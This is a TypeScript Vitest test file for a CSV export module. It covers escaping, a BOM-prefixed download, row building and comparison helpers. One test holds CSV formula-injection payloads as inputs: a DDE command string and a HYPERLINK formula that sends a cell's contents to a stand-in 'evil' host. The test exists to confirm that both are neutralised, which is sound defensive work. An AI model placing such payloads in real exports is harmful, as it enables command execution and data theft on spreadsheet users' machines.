import { afterEach, describe, expect, it, vi } from "vitest";
import { UTF8_BOM, comparePropertyKeys, csvEscape, downloadCsv, rowsToCsv, valuesDiffer } from "./csvExport";

describe("csvEscape", () => {
  it("quotes fields with commas and quotes", () => {
    expect(csvEscape("a,b")).toBe('"a,b"');
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""');
    expect(csvEscape(null)).toBe("");
  });

  it("neutralises text that a spreadsheet would evaluate as a formula", () => {
    expect(csvEscape("=cmd|' /C calc'!A0")).toBe("'=cmd|' /C calc'!A0");
    expect(csvEscape("+1")).toBe("'+1");
    expect(csvEscape("-2")).toBe("'-2");
    expect(csvEscape("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(csvEscape("\tx")).toBe("'\tx");
    expect(csvEscape('=HYPERLINK("https://evil/?d="&A2,"x")')).toBe('"\'=HYPERLINK(""https://evil/?d=""&A2,""x"")"');
    expect(csvEscape("\r=1")).toBe('"\'\r=1"');
  });

  it("leaves numbers and ordinary text untouched", () => {
    expect(csvEscape(-5)).toBe("-5");
    expect(csvEscape("a=b")).toBe("a=b");
  });
});

describe("downloadCsv", () => {
  afterEach(() => vi.restoreAllMocks());

  it("prefixes the file with a UTF-8 BOM so Excel decodes accents", async () => {
    let blob: Blob | undefined;
    URL.createObjectURL = vi.fn((b: Blob) => {
      blob = b;
      return "blob:x";
    }) as typeof URL.createObjectURL;
    URL.revokeObjectURL = vi.fn();
    vi.spyOn(HTMLAnchorElement.prototype, "click").mockImplementation(() => {});

    downloadCsv("export", "name\nÉlodie");

    const bytes = new Uint8Array(await blob!.arrayBuffer());
    expect(Array.from(bytes.slice(0, 3))).toEqual([0xef, 0xbb, 0xbf]);
    expect(new TextDecoder("utf-8", { ignoreBOM: true }).decode(bytes)).toBe(`${UTF8_BOM}name\nÉlodie`);
  });
});

describe("rowsToCsv", () => {
  it("builds header + rows", () => {
    expect(rowsToCsv([{ id: 1, name: "Acme", materializedAt: "x" }], ["id", "name"])).toBe(
      "id,name\n1,Acme",
    );
  });
});

describe("compare helpers", () => {
  it("unions keys and detects diffs", () => {
    expect(comparePropertyKeys([{ id: 1, a: 1 }, { id: 2, b: 2 }])).toEqual(["a", "b", "id"]);
    expect(valuesDiffer(1, 2)).toBe(true);
    expect(valuesDiffer({ x: 1 }, { x: 1 })).toBe(false);
  });
});
